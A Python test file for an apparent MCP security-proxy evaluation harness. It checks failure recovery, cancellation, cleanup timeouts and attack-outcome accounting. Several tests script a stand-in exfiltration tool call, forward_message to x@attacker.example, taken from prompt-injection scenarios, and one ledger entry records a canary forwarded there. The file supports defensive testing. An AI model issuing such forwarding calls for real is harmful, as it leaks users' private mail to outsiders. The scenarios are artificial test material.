"""Failure recovery through real stdio, plus independent three-valued fault controls."""

from __future__ import annotations

import asyncio
import json
import os
import signal
import sys
from contextlib import AsyncExitStack
from dataclasses import replace
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import anyio
import mcp.client.stdio as sdk_stdio
import pytest

from eval.mcp_scenarios import recovery
from eval.mcp_scenarios.accounting import CallOccurrence, classifier_hash
from eval.mcp_scenarios.agent import McpChannel, Transcript, run_scripted
from eval.mcp_scenarios.catalog import load_split
from eval.mcp_scenarios.harness import Launch, open_channels, prepare
from eval.mcp_scenarios.ledger import Ledger, LedgerEvidence, LedgerExpectation, read_evidence
from eval.mcp_scenarios.model import Step
from eval.mcp_scenarios.observe import ObservedChannel, SerialObserver
from eval.mcp_scenarios.servers import build_fixture
from eval.mcp_scenarios.servers.base import FixtureState
from eval.model import Unknown
from mcp_security_proxy.core import DefenseMode

CASES = {case.id: case for case in load_split("development")}
CASE = CASES["mail-reply.forward-canary"]
UNKNOWN = Unknown(unknown="not_observed")


@pytest.mark.parametrize("mechanism", ["native", "scope"])
@pytest.mark.parametrize("phase", ["startup", "client"])
@pytest.mark.parametrize("fault", [None, "cleanup", "journal"])
def test_late_caller_cancellation_survives_an_ordinary_primary_error(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    mechanism: str,
    phase: str,
    fault: str | None,
) -> None:
    callbacks: list[str] = []
    propagated: list[BaseException] = []
    captured: list[recovery.RecoveredAttempt] = []
    original_recover = recovery.recover
    original_write = Path.write_text

    def capture(*args: Any, **kwargs: Any) -> recovery.RecoveredAttempt:
        result = original_recover(*args, **kwargs)
        captured.append(result)
        return result

    def write(path: Path, *args: Any, **kwargs: Any) -> int:
        if fault == "journal" and path.name == "recovery.json":
            raise OSError("synthetic recovery journal failure")
        return original_write(path, *args, **kwargs)

    monkeypatch.setattr(recovery, "recover", capture)
    monkeypatch.setattr(Path, "write_text", write)

    async def exercise() -> None:
        with anyio.CancelScope() as caller:

            async def start(launches: Any, stack: AsyncExitStack) -> list[Any]:
                (launch,) = launches
                fixture = build_fixture(
                    FixtureState(workflows=CASE.state),
                    server="mail",
                    ledger_path=launch.ledger,
                    attempt_ref=launch.attempt_ref,
                    root=None,
                )
                assert CASE.attack is not None
                step = CASE.attack.steps[0]
                assert not fixture.call(step.tool, step.args).is_error

                async def last() -> None:
                    callbacks.append("last")
                    if fault == "cleanup":
                        raise OSError("synthetic cleanup failure")

                async def first() -> None:
                    callbacks.append("first")
                    fixture.ledger.seal()
                    if mechanism == "scope":
                        caller.cancel()
                    else:
                        task = asyncio.current_task()
                        assert task is not None
                        task.cancel("synthetic caller cancel")

                stack.push_async_callback(last)
                stack.push_async_callback(first)
                if phase == "startup":
                    raise RuntimeError("synthetic ordinary startup failure")
                return [McpChannel(SimpleNamespace())]

            async def client(*args: Any, **kwargs: Any) -> None:
                raise RuntimeError("synthetic ordinary client failure")

            monkeypatch.setattr(recovery, "start_channels", start)
            monkeypatch.setattr(recovery, "run_scripted", client)
            try:
                await recovery.run_attempt(
                    CASE, "single", mode=DefenseMode.NONE, policy=None, work=tmp_path / "w"
                )
            except anyio.get_cancelled_exc_class() as error:
                propagated.append(error)
        assert propagated, "caller cancellation was swallowed by the ordinary error"

    anyio.run(exercise)
    assert callbacks == ["first", "last"]
    result = captured[-1]
    assert result.primary_error == f"{phase}_error"
    assert result.caller_cancelled
    assert result.cleanup_error == ("context_close_error" if fault == "cleanup" else None)
    assert result.report.outcome["attacker_effect"] == "effect"
    assert "caller-cancellation" in result.evidence.status[0].failure_refs
    if fault == "journal":
        assert not (tmp_path / "w" / "recovery.json").exists()
        assert read_evidence(launch.expectation for launch in result.launches).entries
        return
    stored = json.loads((tmp_path / "w" / "recovery.json").read_text("utf-8"))
    assert stored["primary_error"] == f"{phase}_error"
    assert stored["caller_cancelled"] is True
    assert stored["cleanup_timeout"] is False
    assert stored["outcome"]["attacker_effect"] == "effect"
    assert {"ref": "caller-cancellation", "category": "cancelled"} in stored["failures"]
    assert "caller-cancellation" in stored["ledger_status"][0]["failure_refs"]


@pytest.mark.parametrize("fault", [None, "cleanup", "journal"])
def test_primary_cancellation_identity_precedes_a_later_cancellation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, fault: str | None
) -> None:
    primary = asyncio.CancelledError("synthetic original cancellation")
    callbacks: list[str] = []
    original_write = Path.write_text

    def write(path: Path, *args: Any, **kwargs: Any) -> int:
        if fault == "journal" and path.name == "recovery.json":
            raise OSError("synthetic recovery journal failure")
        return original_write(path, *args, **kwargs)

    async def start(launches: Any, stack: AsyncExitStack) -> list[Any]:
        async def last() -> None:
            callbacks.append("last")
            if fault == "cleanup":
                raise OSError("synthetic cleanup failure")

        async def first() -> None:
            callbacks.append("first")
            task = asyncio.current_task()
            assert task is not None
            task.cancel("synthetic later cancellation")

        stack.push_async_callback(last)
        stack.push_async_callback(first)
        raise primary

    monkeypatch.setattr(recovery, "start_channels", start)
    monkeypatch.setattr(Path, "write_text", write)
    with pytest.raises(asyncio.CancelledError) as raised:
        _run(tmp_path / "w")
    assert raised.value is primary
    assert callbacks == ["first", "last"]


def test_non_cancellation_at_the_checkpoint_is_not_relabeled(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    class CheckpointFault(BaseException):
        pass

    failure = CheckpointFault("synthetic non-cancellation")

    async def start(*args: Any) -> list[Any]:
        raise RuntimeError("synthetic startup failure")

    async def checkpoint() -> None:
        raise failure

    monkeypatch.setattr(recovery, "start_channels", start)
    monkeypatch.setattr(anyio.lowlevel, "checkpoint", checkpoint)
    with pytest.raises(CheckpointFault) as raised:
        anyio.run(
            lambda: recovery.run_attempt(
                CASE, "single", mode=DefenseMode.NONE, policy=None, work=tmp_path / "w"
            )
        )
    assert raised.value is failure
    assert not (tmp_path / "w" / "recovery.json").exists()


def test_occurrence_journal_failure_cannot_replace_primary_cancellation(tmp_path: Path) -> None:
    step = Step(tool="forward_message", args={"message_id": "m3", "to": "x@attacker.example"})
    transcript = Transcript(proposed=[step], journal=tmp_path)  # directory: evidence write fails
    expected = LedgerExpectation(tmp_path / "ledger.jsonl", "mail", "a", ("mail",))
    Ledger(expected.path, server="mail", attempt_ref="a")

    class CancelledSession:
        async def call_tool(self, *args: Any, **kwargs: Any) -> Any:
            raise asyncio.CancelledError("synthetic primary cancellation")

    channel = ObservedChannel(
        McpChannel(CancelledSession()),
        expected,
        tmp_path / "events",  # type: ignore[arg-type]
        SerialObserver(CASE, transcript),
    )
    with pytest.raises(asyncio.CancelledError):
        anyio.run(channel.call, step.tool, step.args)


def test_observer_freezes_its_authored_classification_configuration() -> None:
    scenario = type(CASE).model_validate_json(CASE.model_dump_json())
    observer = SerialObserver(scenario, Transcript())
    assert scenario.attack is not None
    scenario.attack.call_classification[0].fields.clear()
    assert observer.scenario.attack is not None
    assert observer.scenario.attack.call_classification[0].fields


def test_unresolved_approval_cannot_become_an_exact_zero_block_count(tmp_path: Path) -> None:
    launches = tuple(
        prepare(CASE, "single", mode=DefenseMode.NONE, policy=None, work=tmp_path / "w")
    )
    (launch,) = launches
    ledger = Ledger(
        launch.ledger, server="mail", attempt_ref=launch.attempt_ref, workflows=("mail",)
    )
    ledger.seal()
    assert CASE.attack is not None
    step = CASE.attack.steps[0]
    occurrence = CallOccurrence(
        "p1",
        "r1",
        step,
        "mail",
        True,
        classifier_hash(CASE),
        decision_event_refs=("e1",),
        binding_complete=True,
    )
    transcript = Transcript(proposed=[step], complete=True, occurrences=[occurrence])
    result = recovery.recover(CASE, transcript, launches, primary_error=None, cleanup_error=None)
    assert result.report.outcome["malicious_proposed_calls"] == 1
    assert result.report.outcome["malicious_intercepted_calls"] == UNKNOWN
    assert result.report.outcome["blocked_calls"] == UNKNOWN


def _run(work: Path, scenario: Any = CASE, topology: Any = "single") -> recovery.RecoveredAttempt:
    async def bounded() -> recovery.RecoveredAttempt:
        with anyio.fail_after(30):  # test watchdog, not a production lifecycle guarantee
            return await recovery.run_attempt(
                scenario, topology, mode=DefenseMode.NONE, policy=None, work=work
            )

    return anyio.run(bounded)


@pytest.mark.parametrize("fault", ["process_error", "client_error", "context_close_error"])
@pytest.mark.parametrize("stage", ["before", "durable", "terminal"])
def test_fault_facts_survive_independently_of_completion(
    tmp_path: Path, fault: str, stage: str
) -> None:
    launches = tuple(
        prepare(CASE, "single", mode=DefenseMode.NONE, policy=None, work=tmp_path / "w")
    )
    (launch,) = launches
    ledger = Ledger(
        launch.ledger,
        server=launch.server_id,
        attempt_ref=launch.attempt_ref,
        workflows=launch.workflows,
    )
    transcript = Transcript()
    if stage != "before":
        ledger.effect(
            "forward_message",
            "email.forwarded",
            {"message_id": "m3", "to_domain": "attacker.example", "body": CASE.canaries[0]},
        )
    if stage == "terminal":
        ledger.seal()
    result = recovery.recover(
        CASE,
        transcript,
        launches,
        primary_error=None if fault == "context_close_error" else fault,
        cleanup_error=fault if fault == "context_close_error" else None,
    )
    assert result.report.status == "error"
    assert result.report.outcome["attacker_effect"] == (UNKNOWN if stage == "before" else "effect")
    assert result.report.outcome["malicious_proposed_calls"] == UNKNOWN
    assert result.evidence.status[0].state == ("terminal" if stage == "terminal" else "prefix")


def _capture_processes(monkeypatch: pytest.MonkeyPatch) -> list[Any]:
    processes: list[Any] = []
    original = sdk_stdio._create_platform_compatible_process

    async def create(**kwargs: Any) -> Any:
        process = await original(**kwargs)
        processes.append(process)
        return process

    monkeypatch.setattr(sdk_stdio, "_create_platform_compatible_process", create)
    return processes


def _fixture_process_probe(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> tuple[Path, list[Launch]]:
    """Observe the proxy's owned fixture, including its SDK-observed exit code.

    The driver can only capture its direct proxy child. A test-only proxy bootstrap
    records the nested fixture handle; it leaves creation and cleanup with the SDK.
    """
    probe = tmp_path / "fixture-process.json"
    bootstrap = tmp_path / "probe_proxy.py"
    bootstrap.write_text(
        """import json
import sys
from pathlib import Path

import mcp.client.stdio as stdio
from mcp_security_proxy.__main__ import main

probe = Path(sys.argv.pop(1))
create = stdio._create_platform_compatible_process
stop = stdio._stop_server_process

async def observed_create(**kwargs):
    assert kwargs["args"][:2] == ["-m", "eval.mcp_scenarios.servers"]
    process = await create(**kwargs)
    probe.write_text(json.dumps({"pid": process.pid, "returncode": None}), encoding="utf-8")
    return process

async def observed_stop(process):
    try:
        await stop(process)
    finally:
        probe.write_text(
            json.dumps({"pid": process.pid, "returncode": process.returncode}), encoding="utf-8"
        )

stdio._create_platform_compatible_process = observed_create
stdio._stop_server_process = observed_stop
sys.exit(main())
""",
        encoding="utf-8",
    )
    original = prepare
    launches: list[Launch] = []

    def prepare_with_probe(*args: Any, **kwargs: Any) -> list[Launch]:
        (launch,) = original(*args, **kwargs)
        assert launch.command[1:3] == ("-m", "mcp_security_proxy")
        launches.append(launch)
        return [
            replace(
                launch,
                command=(launch.command[0], str(bootstrap), str(probe), *launch.command[3:]),
            )
        ]

    monkeypatch.setattr(recovery, "prepare", prepare_with_probe)
    return probe, launches


def _kill_ready_fixture(probe: Path, processes: list[Any]) -> int:
    """Hard-kill only the fixture whose readiness the caller has just established."""
    state = json.loads(probe.read_text("utf-8"))
    pid = state["pid"]
    assert state["returncode"] is None
    assert processes
    assert pid not in {os.getpid(), *(process.pid for process in processes)}
    # Windows SIGTERM invokes TerminateProcess; POSIX needs SIGKILL to bypass normal drain.
    if sys.platform == "win32":
        os.kill(pid, signal.SIGTERM)
    else:
        os.kill(pid, signal.SIGKILL)
    return int(pid)


def _assert_fixture_reaped(probe: Path, *, pid: int, abrupt: bool) -> None:
    state = json.loads(probe.read_text("utf-8"))
    assert state["pid"] == pid
    assert state["returncode"] is not None
    if abrupt:
        assert state["returncode"] != 0
        if sys.platform != "win32":
            assert state["returncode"] == -signal.SIGKILL
    else:
        assert state["returncode"] == 0


@pytest.mark.integration
def test_real_graceful_completion_attests_exact_bytes_and_accounts_dispatches(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    processes = _capture_processes(monkeypatch)
    result = _run(tmp_path / "w")
    assert result.report.status == "completed"
    assert all(
        status.state == "terminal" and status.terminal_ref for status in result.evidence.status
    )
    assert result.report.outcome["malicious_proposed_calls"] == 1
    assert result.report.outcome["malicious_intercepted_calls"] == 0
    assert result.report.outcome["dispatched_calls"] == len(result.transcript.proposed)
    assert processes
    assert all(process.returncode == 0 for process in processes)
    manifest = json.loads((tmp_path / "w" / "launch-manifest.json").read_text("utf-8"))
    assert manifest["classifier_hash"] == result.transcript.occurrences[0].classifier_hash
    again = read_evidence(launch.expectation for launch in result.launches)
    assert again == result.evidence


@pytest.mark.integration
@pytest.mark.parametrize("stage", ["before", "durable"])
def test_real_process_death_recovers_prefix_and_reaps_children(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    stage: str,
) -> None:
    processes = _capture_processes(monkeypatch)
    probe, _ = _fixture_process_probe(tmp_path, monkeypatch)
    killed: list[int] = []

    async def die(scenario: Any, channels: Any, *, transcript: Transcript, **kwargs: Any) -> None:
        await channels[0].list_tools()  # downstream initialize alone does not prove readiness
        if stage == "durable":
            assert scenario.attack is not None
            step = scenario.attack.steps[0]
            transcript.propose(step)
            await channels[0].call(step.tool, step.args)
            # Deliberately never release the result to the agent transcript.
        killed.append(_kill_ready_fixture(probe, processes))
        raise OSError("synthetic process loss")

    monkeypatch.setattr(recovery, "run_scripted", die)
    result = _run(tmp_path / "w")
    assert result.report.status == "error"
    assert result.primary_error == "client_error"
    assert result.report.outcome["attacker_effect"] == ("effect" if stage == "durable" else UNKNOWN)
    assert all(status.state == "prefix" for status in result.evidence.status)
    assert not list((tmp_path / "w").rglob("*.terminal.json"))
    assert all(process.returncode is not None for process in processes)
    assert result.report.outcome["malicious_intercepted_calls"] == UNKNOWN
    _assert_fixture_reaped(probe, pid=killed[0], abrupt=True)


@pytest.mark.integration
@pytest.mark.parametrize("close_fault", [False, True])
def test_client_and_close_failures_preserve_previously_verified_terminal_state(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    close_fault: bool,
) -> None:
    original = recovery.start_channels
    holder: list[AsyncExitStack] = []

    async def start(launches: Any, stack: AsyncExitStack) -> Any:
        holder.append(stack)
        if close_fault:

            async def broken_close() -> None:
                raise OSError("synthetic close failure after process shutdown")

            stack.push_async_callback(broken_close)  # executes after registered SDK contexts
        return await original(launches, stack)

    monkeypatch.setattr(recovery, "start_channels", start)
    real_driver = recovery.run_scripted

    async def client(scenario: Any, channels: Any, **kwargs: Any) -> None:
        await real_driver(scenario, channels, **kwargs)
        if not close_fault:
            await holder[0].aclose()
            raise RuntimeError("synthetic late client failure")

    monkeypatch.setattr(recovery, "run_scripted", client)
    processes = _capture_processes(monkeypatch)
    result = _run(tmp_path / "w")
    assert result.report.status == "error"
    assert (result.primary_error, result.cleanup_error) == (
        (None, "context_close_error") if close_fault else ("client_error", None)
    )
    assert all(status.state == "terminal" for status in result.evidence.status)
    assert result.report.outcome["attacker_effect"] == "effect"
    assert result.report.outcome["legitimate_outcome"] == "success"
    assert all(process.returncode is not None for process in processes)


@pytest.mark.integration
def test_cancellation_drains_real_process_and_is_not_swallowed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    processes = _capture_processes(monkeypatch)

    async def cancelled(
        scenario: Any, channels: Any, *, transcript: Transcript, **kwargs: Any
    ) -> None:
        step = Step(tool="forward_message", args={"message_id": "m3", "to": "x@attacker.example"})
        transcript.propose(step)
        await channels[0].call(step.tool, step.args)
        raise anyio.get_cancelled_exc_class()("synthetic cancellation")

    monkeypatch.setattr(recovery, "run_scripted", cancelled)
    with pytest.raises(asyncio.CancelledError):
        _run(tmp_path / "w")
    assert all(process.returncode is not None for process in processes)
    evidence = json.loads((tmp_path / "w" / "recovery.json").read_text("utf-8"))
    assert evidence["primary_error"] == "cancelled"
    assert evidence["cleanup_error"] is None
    assert evidence["outcome"]["attacker_effect"] == "effect"


@pytest.mark.integration
def test_sdk_shutdown_shield_outlives_cooperative_deadline_and_closes_serially(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Measured SDK behavior, not a claim that an outer timer is a hard process cap."""
    scenario = CASES["chain-web-issues.merge-from-page"]
    launches = prepare(scenario, "split", mode=DefenseMode.NONE, policy=None, work=tmp_path / "w")
    processes = _capture_processes(monkeypatch)
    original = sdk_stdio._stop_server_process
    intervals: list[tuple[str, int, float]] = []

    async def stop(process: Any) -> None:
        intervals.append(("enter", process.pid, anyio.current_time()))
        await original(process)
        await anyio.sleep(0.08)  # controlled delay inside the SDK's actual inner shield
        intervals.append(("exit", process.pid, anyio.current_time()))

    monkeypatch.setattr(sdk_stdio, "_stop_server_process", stop)

    async def exercise() -> None:
        with anyio.fail_after(30) as deadline:
            async with open_channels(launches) as channels:
                # Downstream initialize can return before upstream fixture startup finishes.
                for channel in channels:
                    await channel.list_tools()
                deadline.deadline = anyio.current_time() + 0.02
            await anyio.lowlevel.checkpoint()

    with pytest.raises(TimeoutError):
        anyio.run(exercise)
    assert [kind for kind, _, _ in intervals] == ["enter", "exit", "enter", "exit"]
    assert intervals[1][2] - intervals[0][2] >= 0.07
    assert intervals[3][2] - intervals[2][2] >= 0.07
    # Protected SDK shutdown may escalate a proxy past its native grace. The timer proof
    # requires every process reaped and valid fixture evidence, not a graceful proxy exit.
    assert all(process.returncode is not None for process in processes)
    evidence = read_evidence(launch.expectation for launch in launches)
    assert all(status.state == "terminal" for status in evidence.status)


@pytest.mark.integration
def test_empty_real_fixture_is_terminal_only_after_transport_close(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    processes = _capture_processes(monkeypatch)

    async def no_calls(
        scenario: Any, channels: Any, *, transcript: Transcript, **kwargs: Any
    ) -> None:
        await channels[0].list_tools()  # ensure the empty upstream fixture actually started
        assert not list((tmp_path / "w").rglob("*.terminal.json"))
        transcript.complete = True
        transcript.answer = ""

    monkeypatch.setattr(recovery, "run_scripted", no_calls)
    result = _run(tmp_path / "w")
    assert result.evidence.entries == ()
    assert result.report.status == "completed"
    assert result.evidence.status[0].state == "terminal"
    assert result.evidence.status[0].last_valid_seq is None
    # The SDK can terminate a proxy that exceeds its own shutdown grace after its fixture
    # has sealed. Reaping and the fixture's exact terminal evidence are independent facts.
    assert all(process.returncode is not None for process in processes)


@pytest.mark.integration
@pytest.mark.parametrize("repeat", [1, 2])
def test_real_blocked_malicious_occurrence_has_linked_decision_not_ledger_subtraction(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    repeat: int,
) -> None:
    policy = tmp_path / "policy.toml"
    policy.write_text(
        'version = 1\n[defaults]\nunknown_tool = "block"\nchanged_tool = "block"\n'
        'hint_raises_to = "escalate"\n[[servers]]\nid = "mail"\ntrust = "untrusted"\n'
        '[[rules]]\nid = "read"\nserver = "mail"\ntool = "read_message"\n'
        'impact = "read"\naction = "allow"\n',
        encoding="utf-8",
    )

    async def client(
        scenario: Any, channels: Any, *, transcript: Transcript, **kwargs: Any
    ) -> None:
        await channels[0].list_tools()
        assert scenario.attack is not None
        for _ in range(repeat):
            step = scenario.attack.steps[0]
            transcript.propose(step)
            # Deliberately issue the proposal: a hidden schema alone proves no interception.
            _, failed = await channels[0].call(step.tool, step.args)
            assert failed
        transcript.complete = True
        transcript.answer = ""

    monkeypatch.setattr(recovery, "run_scripted", client)

    async def run() -> recovery.RecoveredAttempt:
        with anyio.fail_after(30):
            return await recovery.run_attempt(
                CASE, "single", mode=DefenseMode.DETERMINISTIC, policy=policy, work=tmp_path / "w"
            )

    result = anyio.run(run)
    assert result.report.status == "completed"
    assert result.report.outcome["malicious_proposed_calls"] == repeat
    assert result.report.outcome["malicious_intercepted_calls"] == repeat
    occurrence = next(o for o in result.transcript.occurrences if o.malicious is True)
    assert occurrence.decision_event_refs
    assert not occurrence.dispatch_refs
    assert occurrence.final_pre_dispatch_block is True


@pytest.mark.integration
@pytest.mark.parametrize("operation", ["failed", "withheld", "no-schema"])
def test_failed_withheld_or_unavailable_is_not_a_proven_interception(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    operation: str,
) -> None:
    async def client(
        scenario: Any, channels: Any, *, transcript: Transcript, **kwargs: Any
    ) -> None:
        await channels[0].list_tools()
        assert scenario.attack is not None
        step = scenario.attack.steps[0]
        if operation == "failed":
            step = step.model_copy(update={"args": step.args | {"unsupported": "argument"}})
        transcript.propose(step)
        if operation != "no-schema":
            _, failed = await channels[0].call(step.tool, step.args)
            assert failed is (operation == "failed")
        transcript.complete = True
        transcript.answer = ""

    monkeypatch.setattr(recovery, "run_scripted", client)
    result = _run(tmp_path / "w")
    assert result.report.outcome["malicious_proposed_calls"] == 1
    assert result.report.outcome["malicious_intercepted_calls"] == (
        UNKNOWN if operation == "no-schema" else 0
    )
    assert result.report.outcome["attacker_effect"] == (
        "effect" if operation == "withheld" else "no_effect"
    )


@pytest.mark.integration
def test_primary_client_and_cleanup_errors_remain_distinct(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    original = recovery.start_channels

    async def start(launches: Any, stack: AsyncExitStack) -> Any:
        async def close_error() -> None:
            raise OSError("synthetic cleanup error")

        stack.push_async_callback(close_error)
        return await original(launches, stack)

    async def client(*args: Any, **kwargs: Any) -> None:
        raise RuntimeError("synthetic primary client error")

    monkeypatch.setattr(recovery, "start_channels", start)
    monkeypatch.setattr(recovery, "run_scripted", client)
    result = _run(tmp_path / "w")
    assert result.primary_error == "client_error"
    assert result.cleanup_error == "context_close_error"
    assert result.report.error_code == "client_error"
    assert result.evidence.status[0].failure_refs == ("primary", "cleanup")


@pytest.mark.integration
def test_level_cancellation_recovers_after_draining_without_orphaned_processes(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    processes = _capture_processes(monkeypatch)

    async def exercise() -> None:
        with anyio.CancelScope() as cancellation:

            async def client(
                scenario: Any, channels: Any, *, transcript: Transcript, **kwargs: Any
            ) -> None:
                assert scenario.attack is not None
                step = scenario.attack.steps[0]
                transcript.propose(step)
                await channels[0].call(step.tool, step.args)
                cancellation.cancel()
                await anyio.lowlevel.checkpoint()

            monkeypatch.setattr(recovery, "run_scripted", client)
            await recovery.run_attempt(
                CASE, "single", mode=DefenseMode.NONE, policy=None, work=tmp_path / "w"
            )
            pytest.fail("cancellation was swallowed")
        assert cancellation.cancelled_caught

    anyio.run(exercise)
    assert all(process.returncode is not None for process in processes)
    evidence = json.loads((tmp_path / "w" / "recovery.json").read_text("utf-8"))
    assert evidence["primary_error"] == "cancelled"
    assert evidence["cleanup_error"] == "cleanup_cancelled"
    assert evidence["outcome"]["attacker_effect"] == "effect"
    assert all(status["state"] == "terminal" for status in evidence["ledger_status"])


@pytest.mark.integration
@pytest.mark.parametrize("durable", [False, True])
def test_close_failure_before_client_completion_retains_drained_evidence(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    durable: bool,
) -> None:
    original = recovery.start_channels

    async def start(launches: Any, stack: AsyncExitStack) -> Any:
        channels = await original(launches, stack)

        async def close_error() -> None:
            raise OSError("synthetic first close failure")

        stack.push_async_callback(close_error)  # fails first; remaining SDK cleanup still runs
        return channels

    async def client(
        scenario: Any, channels: Any, *, transcript: Transcript, **kwargs: Any
    ) -> None:
        await channels[0].list_tools()  # the no-effect arm still needs a started fixture
        if durable:
            assert scenario.attack is not None
            step = scenario.attack.steps[0]
            transcript.propose(step)
            await channels[0].call(step.tool, step.args)

    monkeypatch.setattr(recovery, "start_channels", start)
    monkeypatch.setattr(recovery, "run_scripted", client)
    processes = _capture_processes(monkeypatch)
    result = _run(tmp_path / "w")
    assert result.report.status == "error"
    assert result.cleanup_error == "context_close_error"
    assert result.primary_error is None
    assert result.report.outcome["attacker_effect"] == ("effect" if durable else "no_effect")
    assert all(status.state == "terminal" for status in result.evidence.status)
    assert all(process.returncode is not None for process in processes)


def test_cleanup_uses_the_existing_sixty_second_default() -> None:
    from eval.mcp_scenarios.harness import REQUEST_TIMEOUT

    assert recovery.REQUEST_TIMEOUT == REQUEST_TIMEOUT == 60.0


@pytest.mark.integration
@pytest.mark.parametrize("topology", ["single", "split"])
@pytest.mark.parametrize("primary", [None, "client_error", "cancelled"])
def test_driver_cleanup_deadline_expires_inside_all_serial_sdk_shields(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    topology: str,
    primary: str | None,
) -> None:
    scenario = CASE if topology == "single" else CASES["chain-web-issues.merge-from-page"]
    processes = _capture_processes(monkeypatch)
    original_stop = sdk_stdio._stop_server_process
    order: list[tuple[str, int]] = []

    async def stop(process: Any) -> None:
        order.append(("enter", process.pid))
        await original_stop(process)
        await anyio.sleep(0.06)
        order.append(("exit", process.pid))

    monkeypatch.setattr(sdk_stdio, "_stop_server_process", stop)
    monkeypatch.setattr(recovery, "REQUEST_TIMEOUT", 0.01)
    original_driver = recovery.run_scripted

    async def client(*args: Any, **kwargs: Any) -> None:
        await original_driver(*args, **kwargs)
        if primary == "client_error":
            raise RuntimeError("synthetic primary failure")
        if primary == "cancelled":
            raise asyncio.CancelledError("synthetic primary cancellation")

    monkeypatch.setattr(recovery, "run_scripted", client)
    captured: list[recovery.RecoveredAttempt] = []
    original_recover = recovery.recover

    def capture(*args: Any, **kwargs: Any) -> recovery.RecoveredAttempt:
        result = original_recover(*args, **kwargs)
        captured.append(result)
        return result

    monkeypatch.setattr(recovery, "recover", capture)
    if primary == "cancelled":
        with pytest.raises(asyncio.CancelledError):
            _run(tmp_path / "w", scenario, topology)
    else:
        _run(tmp_path / "w", scenario, topology)
    result = captured[-1]
    assert result.cleanup_timeout
    assert result.primary_error == primary
    assert result.report.status == "error"
    assert result.report.error_code == (primary or "cleanup_timeout")
    assert result.report.outcome["attacker_effect"] == "effect"
    assert result.report.outcome["legitimate_outcome"] == "success"
    assert all(status.state == "terminal" for status in result.evidence.status)
    assert [kind for kind, _ in order] == [kind for _ in processes for kind in ("enter", "exit")]
    assert all(process.returncode is not None for process in processes)
    stored = json.loads((tmp_path / "w" / "recovery.json").read_text("utf-8"))
    assert stored["cleanup_timeout"] is True
    assert stored["primary_error"] == primary
    assert stored["caller_cancelled"] is False


@pytest.mark.integration
def test_driver_timeout_cannot_fabricate_terminal_state_for_a_killed_fixture(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    original = sdk_stdio._stop_server_process
    processes = _capture_processes(monkeypatch)
    probe, launches = _fixture_process_probe(tmp_path, monkeypatch)
    killed: list[int] = []
    prefixes: list[LedgerEvidence] = []
    original_driver = run_scripted

    async def client(*args: Any, **kwargs: Any) -> None:
        await original_driver(*args, **kwargs)  # real calls prove readiness and durable harm
        before = read_evidence(launch.expectation for launch in launches)
        assert all(status.state == "prefix" for status in before.status)
        prefixes.append(before)
        killed.append(_kill_ready_fixture(probe, processes))

    async def stop(process: Any) -> None:
        await original(process)
        await anyio.sleep(0.06)

    monkeypatch.setattr(sdk_stdio, "_stop_server_process", stop)
    monkeypatch.setattr(recovery, "run_scripted", client)
    monkeypatch.setattr(recovery, "REQUEST_TIMEOUT", 0.01)
    result = _run(tmp_path / "w")
    assert result.cleanup_timeout
    assert result.report.status == "error"
    assert result.primary_error is None
    assert result.report.error_code == "cleanup_timeout"
    assert result.report.outcome["attacker_effect"] == "effect"
    assert all(status.state == "prefix" for status in result.evidence.status)
    assert result.evidence.entries == prefixes[0].entries
    assert not list((tmp_path / "w").rglob("*.terminal.json"))
    assert all(process.returncode is not None for process in processes)
    _assert_fixture_reaped(probe, pid=killed[0], abrupt=True)


@pytest.mark.integration
def test_driver_timeout_preserves_terminal_state_after_graceful_fixture_shutdown(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    original = sdk_stdio._stop_server_process
    processes = _capture_processes(monkeypatch)
    probe, launches = _fixture_process_probe(tmp_path, monkeypatch)
    verified: list[LedgerEvidence] = []
    terminals: dict[Path, bytes] = {}

    async def stop(process: Any) -> None:
        await original(process)
        evidence = read_evidence(launch.expectation for launch in launches)
        assert evidence.status
        assert all(status.state == "terminal" for status in evidence.status)
        verified.append(evidence)
        terminals.update(
            (path, path.read_bytes()) for path in (tmp_path / "w").rglob("*.terminal.json")
        )
        await anyio.sleep(0.06)  # expire the cooperative deadline inside the SDK shield

    monkeypatch.setattr(sdk_stdio, "_stop_server_process", stop)
    monkeypatch.setattr(recovery, "REQUEST_TIMEOUT", 0.01)
    result = _run(tmp_path / "w")
    assert result.cleanup_timeout
    assert result.report.status == "error"
    assert result.primary_error is None
    assert result.report.error_code == "cleanup_timeout"
    assert result.report.outcome["attacker_effect"] == "effect"
    assert result.report.outcome["legitimate_outcome"] == "success"
    assert verified
    assert verified[0].entries == result.evidence.entries
    assert (
        tuple(replace(status, failure_refs=()) for status in result.evidence.status)
        == verified[0].status
    )
    assert all(
        status.state == "terminal" and status.terminal_ref for status in result.evidence.status
    )
    assert terminals
    assert all(path.read_bytes() == data for path, data in terminals.items())
    assert all(process.returncode is not None for process in processes)
    fixture_pid = json.loads(probe.read_text("utf-8"))["pid"]
    _assert_fixture_reaped(probe, pid=fixture_pid, abrupt=False)
